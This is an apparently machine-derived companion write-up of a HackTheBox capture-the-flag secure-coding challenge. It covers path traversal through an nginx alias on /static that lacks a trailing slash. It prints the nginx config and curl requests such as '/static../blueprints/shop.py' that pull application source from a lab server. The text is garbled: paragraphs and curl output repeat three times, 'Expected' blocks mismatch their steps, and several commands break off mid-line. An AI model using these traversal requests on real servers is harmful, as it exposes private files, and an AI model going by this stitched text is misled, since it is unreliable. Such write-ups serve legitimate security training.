# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-58B8C6550E3AD016`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: secure_coding/Stoneforge's Domain/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/secure_coding/Stoneforge's%20Domain/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Stoneforge's Domain 5th February 2025 Prepared By: Pyp Challenge Author(s): Pyp Difficulty: Easy

## Concept

Stoneforge's Domain 5th February 2025 Prepared By: Pyp Challenge Author(s): Pyp Difficulty: Easy

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nginx configuration understanding.
- Basic Python code understanding.

## Tools

curl, python, file, docker

## Phases

### exploitation: Analyzing the source code and the report

Let us begin looking at the Dockerfile: 1. The user that runs the server is www-data (this is a precautionary method since if remote code execution is available, I avoid some issues) 2. The HTTP server has a logging format that logs the information on the /stdout but I tailored it to have a proper log file: 4. The server seems to have a proper configuration but there is an alias for the /static path defined: So let us proceed to look at the vulnerabilities:

Documented artifact:
# Copy the configuration files
COPY --chmod=646 config/nginx.conf /etc/nginx/nginx.conf
COPY config/supervisord.conf /etc/supervisord.conf
COPY config/samba.conf /etc/samba/smb.conf
COPY config/postgresql.conf /etc/postgresql/17/main/postgresql.conf

**Expected:** [program:nginx]
command=nginx -g 'daemon off;'
autostart=true
autorestart=true
stdout_logfile=/var/log/nginx/access.log
stdout_logfile_maxbytes=0
stderr_logfile=/var/log/nginx/error.log
stderr_logfile_maxbytes=0

### exploitation: Analyzing the source code and the report (command 2)

Let us begin looking at the Dockerfile: 1. The user that runs the server is www-data (this is a precautionary method since if remote code execution is available, I avoid some issues) 2. The HTTP server has a logging format that logs the information on the /stdout but I tailored it to have a proper log file: 4. The server seems to have a proper configuration but there is an alias for the /static path defined: So let us proceed to look at the vulnerabilities:

Documented artifact:
user www-data;
pid /run/nginx.pid;
error_log /dev/stderr info;

events {
    worker_connections 1024;
}

http {
    server_tokens off;
    log_format docker '$remote_addr - $remote_user [$time_local] "$request" '
                      '$status $body_bytes_sent "$http_referer" '
                      '"$http_user_agent" "$http_x_forwarded_for"';

    access_log /dev/stdout docker;

    include /etc/nginx/mime.types;

    server {
        listen 3000;
        server_name _;

        charset utf-8;
        client_max_body_size 5M;

        location /static {
            alias /www/application/app/static/;
        }

        location / {
            proxy_pass http://127.0.0.1:8000;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
            proxy_set_header X-Forwarded-Proto $scheme;
        }
    }
}

**Expected:** [program:nginx]
command=nginx -g 'daemon off;'
autostart=true
autorestart=true
stdout_logfile=/var/log/nginx/access.log
stdout_logfile_maxbytes=0
stderr_logfile=/var/log/nginx/error.log
stderr_logfile_maxbytes=0

### exploitation: Analyzing the source code and the report (command 3)

Let us begin looking at the Dockerfile: 1. The user that runs the server is www-data (this is a precautionary method since if remote code execution is available, I avoid some issues) 2. The HTTP server has a logging format that logs the information on the /stdout but I tailored it to have a proper log file: 4. The server seems to have a proper configuration but there is an alias for the /static path defined: So let us proceed to look at the vulnerabilities:

Documented artifact:
location /static {
    alias /www/application/app/static/;
}

**Expected:** [program:nginx]
command=nginx -g 'daemon off;'
autostart=true
autorestart=true
stdout_logfile=/var/log/nginx/access.log
stdout_logfile_maxbytes=0
stderr_logfile=/var/log/nginx/error.log
stderr_logfile_maxbytes=0

### analysis: Path Traversal

To first understand this, we need to look at the location directive: Let us observe the following requests: Both return 200, isnt that odd ? Let us follow the steps the server took: 1. When I send a request /static/css/styles.css it follows the location directive according to the Nginx configuration file: 2. It then appends the remaining part to the path specified: The 2nd request behaves the same: Now that cannot be much, but what happens when we introduce traversal characters: We are met with

Documented artifact:
The syntax for the location directive is as follows:

location [modifier] /path/to/URL {    # other directives}

The modifier is optional and can be one of the following:

    =: Exact match
    ~: Case-sensitive regular expression match
    ~*: Case-insensitive regular expression match
    ^~: Prefix match (stop searching if this matches)

**Expected:** ╰─[:)] % curl 'http://127.0.0.1/static/css/styles.css' --path-as-is -I
HTTP/1.1 200 OK
Server: nginx
Date: Mon, 10 Mar 2025 06:34:57 GMT
Content-Type: text/css
Content-Length: 7628
Last-Modified: Sun, 09 Mar 2025 18:11:44 GMT
Connection: keep-alive
ETag: "67cdd9e0-1dcc"
Accept-Ranges: bytes

╰─[:)] % curl 'http://127.0.0.1/staticcss/styles.css' --path-as-is -I 
HTTP/1.1 200 OK
Server: nginx
Date: Mon, 10 Mar 2025 06:35:14 GMT
Content-Type: text/css
Content-Length: 7628
Last-Modified: Sun, 09 Mar 2025 18:11:44 GMT
Connection: keep-alive
ETag: "67cdd9e0-1dcc"
Accept-Ranges: bytes
...
╰─[:)] % curl 'http://127.0.0.1/static..' --path-as-is -I
HTTP/1.1 301 Moved Permanently
Server: nginx
Date: Mon, 10 Mar 2025 06:43:03 GMT
Content-Type: text/html
Content-Length: 162
Location: http://127.0.0.1:3000/static../
Connection: keep-alive
...
╰─[:)] % curl 'http://127.0.0.1/static../blueprints/shop.py' --path-as-is -I
HTTP/1.1 200 OK
Server: nginx
Date: Mon, 10 Mar 2025 06:52:24 GMT
Content-Type: text/plain; charset=utf-8
Content-Length: 4837
Last-Modified: Mon, 10 Mar 2025 04:59:55 GMT
Connection: keep-alive
ETag: "67ce71cb-12e5"
Accept-Ranges: bytes
...
╰─[:)] % curl 'http://127.0.0.1/static.

### analysis: Path Traversal (command 2)

To first understand this, we need to look at the location directive: Let us observe the following requests: Both return 200, isnt that odd ? Let us follow the steps the server took: 1. When I send a request /static/css/styles.css it follows the location directive according to the Nginx configuration file: 2. It then appends the remaining part to the path specified: The 2nd request behaves the same: Now that cannot be much, but what happens when we introduce traversal characters: We are met with

Documented artifact:
location /static { alias /www/application/app/static/; }

**Expected:** ╰─[:)] % curl 'http://127.0.0.1/static/css/styles.css' --path-as-is -I
HTTP/1.1 200 OK
Server: nginx
Date: Mon, 10 Mar 2025 06:34:57 GMT
Content-Type: text/css
Content-Length: 7628
Last-Modified: Sun, 09 Mar 2025 18:11:44 GMT
Connection: keep-alive
ETag: "67cdd9e0-1dcc"
Accept-Ranges: bytes

╰─[:)] % curl 'http://127.0.0.1/staticcss/styles.css' --path-as-is -I 
HTTP/1.1 200 OK
Server: nginx
Date: Mon, 10 Mar 2025 06:35:14 GMT
Content-Type: text/css
Content-Length: 7628
Last-Modified: Sun, 09 Mar 2025 18:11:44 GMT
Connection: keep-alive
ETag: "67cdd9e0-1dcc"
Accept-Ranges: bytes
...
╰─[:)] % curl 'http://127.0.0.1/static..' --path-as-is -I
HTTP/1.1 301 Moved Permanently
Server: nginx
Date: Mon, 10 Mar 2025 06:43:03 GMT
Content-Type: text/html
Content-Length: 162
Location: http://127.0.0.1:3000/static../
Connection: keep-alive
...
╰─[:)] % curl 'http://127.0.0.1/static../blueprints/shop.py' --path-as-is -I
HTTP/1.1 200 OK
Server: nginx
Date: Mon, 10 Mar 2025 06:52:24 GMT
Content-Type: text/plain; charset=utf-8
Content-Length: 4837
Last-Modified: Mon, 10 Mar 2025 04:59:55 GMT
Connection: keep-alive
ETag: "67ce71cb-12e5"
Accept-Ranges: bytes
...
╰─[:)] % curl 'http://127.0.0.1/static.

### analysis: Path Traversal (command 3)

To first understand this, we need to look at the location directive: Let us observe the following requests: Both return 200, isnt that odd ? Let us follow the steps the server took: 1. When I send a request /static/css/styles.css it follows the location directive according to the Nginx configuration file: 2. It then appends the remaining part to the path specified: The 2nd request behaves the same: Now that cannot be much, but what happens when we introduce traversal characters: We are met with

Documented artifact:
url = http://127.0.0.1/static/css/styles.css
location = /static
path = /css/styles.css
full path = /www/application/app/static/ + path
full path = /www/application/app/static//css/styles.css

**Expected:** ╰─[:)] % curl 'http://127.0.0.1/static/css/styles.css' --path-as-is -I
HTTP/1.1 200 OK
Server: nginx
Date: Mon, 10 Mar 2025 06:34:57 GMT
Content-Type: text/css
Content-Length: 7628
Last-Modified: Sun, 09 Mar 2025 18:11:44 GMT
Connection: keep-alive
ETag: "67cdd9e0-1dcc"
Accept-Ranges: bytes

╰─[:)] % curl 'http://127.0.0.1/staticcss/styles.css' --path-as-is -I 
HTTP/1.1 200 OK
Server: nginx
Date: Mon, 10 Mar 2025 06:35:14 GMT
Content-Type: text/css
Content-Length: 7628
Last-Modified: Sun, 09 Mar 2025 18:11:44 GMT
Connection: keep-alive
ETag: "67cdd9e0-1dcc"
Accept-Ranges: bytes
...
╰─[:)] % curl 'http://127.0.0.1/static..' --path-as-is -I
HTTP/1.1 301 Moved Permanently
Server: nginx
Date: Mon, 10 Mar 2025 06:43:03 GMT
Content-Type: text/html
Content-Length: 162
Location: http://127.0.0.1:3000/static../
Connection: keep-alive
...
╰─[:)] % curl 'http://127.0.0.1/static../blueprints/shop.py' --path-as-is -I
HTTP/1.1 200 OK
Server: nginx
Date: Mon, 10 Mar 2025 06:52:24 GMT
Content-Type: text/plain; charset=utf-8
Content-Length: 4837
Last-Modified: Mon, 10 Mar 2025 04:59:55 GMT
Connection: keep-alive
ETag: "67ce71cb-12e5"
Accept-Ranges: bytes
...
╰─[:)] % curl 'http://127.0.0.1/static.

### flag_recovery: Getting the flag

After all vulnerabilities are fixed, then getting the flag should be quite simple:

**Expected:** # Change your IP and PORT number
╰─[:)] % curl --http0.9  http://127.0.0.1:1337
[+] Static analysis passed!
[*] Starting dynamic analysis...
[*] Stage 1: Testing endpoints
[+] Stage 1 passed!
[*] Stage 2: Testing login and registration
[+] Stage 2 passed!
[*] Stage 3: Checking vulnerabilities ...
[+] Stage 3 passed!
[+] Flag: HTB{...}

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `secure_coding/Stoneforge's Domain/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/secure_coding/Stoneforge's%20Domain/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
